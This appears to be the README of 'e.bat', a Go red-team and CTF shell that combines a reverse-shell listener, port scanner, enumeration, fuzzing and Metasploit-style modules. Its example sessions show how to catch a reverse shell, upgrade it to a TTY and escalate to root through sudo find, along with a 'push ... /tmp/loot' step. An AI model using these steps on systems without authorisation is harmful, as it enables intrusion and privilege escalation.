<div align="center">

<img src="banner.svg" width="100%" alt="e.bat banner">

# e.bat

### One static Go binary. A complete CTF / red-team shell.

[![Go](https://img.shields.io/badge/Go-1.21%2B-00ADD8?style=for-the-badge&logo=go&logoColor=white)](https://go.dev)
[![Linux](https://img.shields.io/badge/Linux-PTY-2f9e44?style=for-the-badge&logo=linux&logoColor=white)](https://www.kernel.org)
[![MIT](https://img.shields.io/badge/MIT-a7c080?style=for-the-badge)](LICENSE)
[![Binary](https://img.shields.io/badge/binary-1%20file-db7f3f?style=for-the-badge)](https://github.com/ex6p/e.bat)
[![Web](https://img.shields.io/badge/web%20UI-builtin-83c092?style=for-the-badge)](https://github.com/ex6p/e.bat)
[![Docs](https://img.shields.io/badge/docs-GitHub%20Pages-a7c080?style=for-the-badge=github&logoColor=white)](https://ex6p.github.io/e.bat/)

<br>

**`e.cat` gives you a real TTY — not a pipe.**

`Ctrl+C` · `Ctrl+Z` · `fg` · `vi` · `top` · `su` · `sudo -i`

<img src="terminal.svg" width="100%" alt="e.bat terminal demo">

</div>

---

<div align="center">

`REPL` &nbsp;·&nbsp; `sessions` &nbsp;·&nbsp; `PTY jobs` &nbsp;·&nbsp; `modules` &nbsp;·&nbsp; `web UI` &nbsp;·&nbsp; `native tools`

</div>

---

## Quick start

```bash
curl -fsSL https://raw.githubusercontent.com/ex6p/e.bat/main/install.sh | sh
e.bat
```

```text
e.bat$ > catch 4444
e.bat$ > sh1
www-data@osboxes:/home/www-data$ python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@osboxes:/home/www-data$ ^Z
[1]+  Stopped
www-data@osboxes:/home/www-data$ stty raw -echo; fg
www-data@osboxes:/home/www-data$ reset
www-data@osboxes:/home/www-data$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Screenshots

### Port scan

<img src="screenshots/scan.png" width="100%" alt="e.map port scan">

### PTY shell

<img src="screenshots/shell.png" width="100%" alt="e.cat PTY shell">

### Fuzzing

<img src="screenshots/fuzz.png" width="100%" alt="e.gofuzzy output">

### Local enumeration

<img src="screenshots/lse.png" width="100%" alt="e.lse output">

---

## At a glance

<table>
<tr>
<td align="center" width="25%">
<b>1</b><br>binary
</td>
<td align="center" width="25%">
<b>0</b><br>runtime deps
</td>
<td align="center" width="25%">
<b>9</b><br>isolated sessions
</td>
<td align="center" width="25%">
<b>8</b><br>native tools
</td>
</tr>
</table>

---

## Why e.bat

<table>
<tr>
<td width="50%">

### Single binary
No Python, no runtime packages, no dependency hell. One static file you can drop on any Linux box.

</td>
<td width="50%">

### Real PTY
Background shells keep their TTY. Detach, reattach, keep `vi`, `top`, `su` alive.

</td>
</tr>
<tr>
<td>

### Isolated sessions
`s1..s9` with separate vars, module, cwd, history and jobs.

</td>
<td>

### Metasploit-style modules
`use`, `options`, `run`, `back`, `search`, `show payloads`.

</td>
</tr>
<tr>
<td>

### Native `e.*` tools
`e.cat`, `e.map`, `e.ping`, `e.pspy`, `e.lse`, `e.gofuzzy`, `e.wget`, `e.ford`.

</td>
<td>

### Web UI
Same engine in the browser. Rectangular, colored, keyboard-friendly.

</td>
</tr>
</table>

---

## Workflow

```text
  connect                 enumerate               exploit                 loot
┌───────────┐      ┌───────────────┐      ┌───────────────┐      ┌───────────────┐
│ catch     │ ───▶ │ e.map / e.lse │ ───▶ │ use / run     │ ───▶ │ sessions /    │
│ sh1..shN  │      │ e.pspy        │      │ e.gofuzzy     │      │ files / report│
└───────────┘      └───────────────┘      └───────────────┘      └───────────────┘
```


---

## e.bat vs the usual workflow

<table>
<tr>
<th></th><th>bare shell</th><th>python pty</th><th>e.bat</th>
</tr>
<tr>
<td><b>Real TTY</b></td>
<td>no</td><td>manual</td><td><b>yes</b></td>
</tr>
<tr>
<td><b>Detach / reattach</b></td>
<td>no</td><td>no</td><td><b>Ctrl+G / fg</b></td>
</tr>
<tr>
<td><b>Background jobs</b></td>
<td>tmux only</td><td>tmux only</td><td><b>built-in</b></td>
</tr>
<tr>
<td><b>Native scan / fuzz / privesc</b></td>
<td>external</td><td>external</td><td><b>built-in</b></td>
</tr>
<tr>
<td><b>Isolated sessions</b></td>
<td>no</td><td>no</td><td><b>s1..s9</b></td>
</tr>
<tr>
<td><b>Web UI</b></td>
<td>no</td><td>no</td><td><b>yes</b></td>
</tr>
<tr>
<td><b>Single static binary</b></td>
<td>yes</td><td>no</td><td><b>yes</b></td>
</tr>
</table>

---

## Toolbelt

<div align="center">

`e.cat` &nbsp; `e.map` &nbsp; `e.ping` &nbsp; `e.pspy` &nbsp; `e.lse` &nbsp; `e.gofuzzy` &nbsp; `e.wget` &nbsp; `e.ford` &nbsp; `catch` &nbsp; `sh1..shN` &nbsp; `use` &nbsp; `run` &nbsp; `jobs` &nbsp; `sessions` &nbsp; `web`

</div>

---

## Native tools

| Command | Replaces | Highlights |
|---|---|---|
| `e.cat` / `catch` | nc / ncat | TCP/UDP, `-lvnp`, `-z`, `-e/-c`, `-L`, `--broker`, `--tty`, `-i/-o`, unix sockets, **real PTY** |
| `e.map` / `emap` | nmap | connect/UDP, `-sV` probes, CIDR/ranges, `--top-ports`, `-oN/-oX` |
| `e.ping` / `eping` | ping | raw ICMP + TCP fallback |
| `e.pspy` / `pspy` | pspy | `/proc` snooping, 1 ms default, Ctrl+C stop |
| `e.lse` / `lse` | lse.sh | Linux Smart Enumeration, 12 sections |
| `e.gofuzzy` / `gofuzzy` | gofuzzy | `FUZZ` anywhere, raw HTTP `-request`, `-ac` |
| `e.wget` / `wget` | wget | `-O -P -i -c -q -U -T -t --spider -r -l` |
| `e.ford` / `eford` | chisel / socat | TCP/UDP forward, SOCKS5 `-D` |

Shells become `sh1, sh2, ...`:

```text
e.bat$ > catch 4444
e.bat$ > sh
e.bat$ > sh1
e.bat$ > send sh1 id
e.bat$ > push sh1 /tmp/loot
e.bat$ > kill sh1
```

---

## Examples

<details open>
<summary><b>1. Reverse shell with a full TTY</b></summary>

```text
e.bat$ > catch 4444
e.bat$ > sh1
www-data@osboxes:/home/www-data$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@osboxes:/home/www-data$ sudo -l
User www-data may run the following commands:
    (root) NOPASSWD: /usr/bin/find
www-data@osboxes:/home/www-data$ sudo find . -exec /bin/sh -p \;
# id
uid=0(root) gid=0(root) groups=0(root)
```

</details>

<details>
<summary><b>2. Port scan + service versions</b></summary>

```text
e.bat$ > e.map -sV --top-ports 100 10.10.10.5
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1
80/tcp   open  http    Apache httpd 2.4.49
3306/tcp open  mysql   MySQL 5.7.32
```

</details>

<details>
<summary><b>3. Process snooping</b></summary>

```text
e.bat$ > e.pspy
=== e.pspy (interval 1ms) ===
[19:31:02.114]   29322 root /usr/sbin/cron -f
[19:31:02.118]   29401 root /bin/sh -c /opt/backup.sh
[19:31:02.140]   29402 root /usr/bin/tar czf /root/backup.tar.gz /var/www
```

</details>

<details>
<summary><b>4. Linux Smart Enumeration</b></summary>

```text
e.bat$ > e.lse -l 1 -s fst,sud
=== (fst) file system ===
[!] fst020 Uncommon setuid binaries yes!
---
/mnt/nfs/bash
/usr/bin/ksu
[!] sud010 Can we list sudo commands without a password? yes!
---
User b1tfilder may run the following commands:
    (ALL) ALL
```

</details>

<details>
<summary><b>5. Fuzzing</b></summary>

```text
e.bat$ > e.gofuzzy -request req.txt -w /opt/SecLists/Discovery/Web-Content/common.txt -ac
[19:35:10] admin        [200]
[19:35:11] login        [200]
[19:35:12] backup       [403]
```

</details>

<details>
<summary><b>6. Sessions</b></summary>

```text
e.bat$ > session new s1
e.bat[s1]$ > set target 10.10.10.5
e.bat[s1]$ > use gobuster
e.bat[s1](gobuster)$ > run
```

</details>

---

## Sessions

```text
e.bat$ > session new s1
e.bat[s1]$ > set target 10.10.10.5
e.bat[s1]$ > use gobuster
e.bat[s1](gobuster)$ > run
```

Each session is an isolated workspace: own variables, module, cwd, history and background jobs.

---

## Modules

```text
e.bat$ > search privilege
e.bat$ > use unix/privesc
e.bat$ > options
e.bat$ > run
e.bat$ > back
```

Metasploit-style flow with `use`, `options`, `run`, `back`, `search`, `show payloads`, `show targets`.

---

## Web UI

```bash
./e.bat --web --web-port 8080
```

Rectangular, high-contrast Everforest theme with colored buttons.

Tabs: **Console · Modules · Sessions · Jobs · Vars · Files · Docs · RevShell**

---

## Install

```bash
curl -fsSL https://raw.githubusercontent.com/ex6p/e.bat/main/install.sh | sh
```

```text
--no-deps       skip dependencies
--build         force build from source
--dest <dir>    install destination
--uninstall     remove e.bat
--yes, -y       no confirmation
```

## Build

```bash
go build -o e.bat .
```

Requires Go 1.21+ and Linux for PTY features.

---

<div align="center">

### `e.bat` — stay in the shell.

[MIT](LICENSE) &nbsp;·&nbsp; [github.com/ex6p/e.bat](https://github.com/ex6p/e.bat)

</div>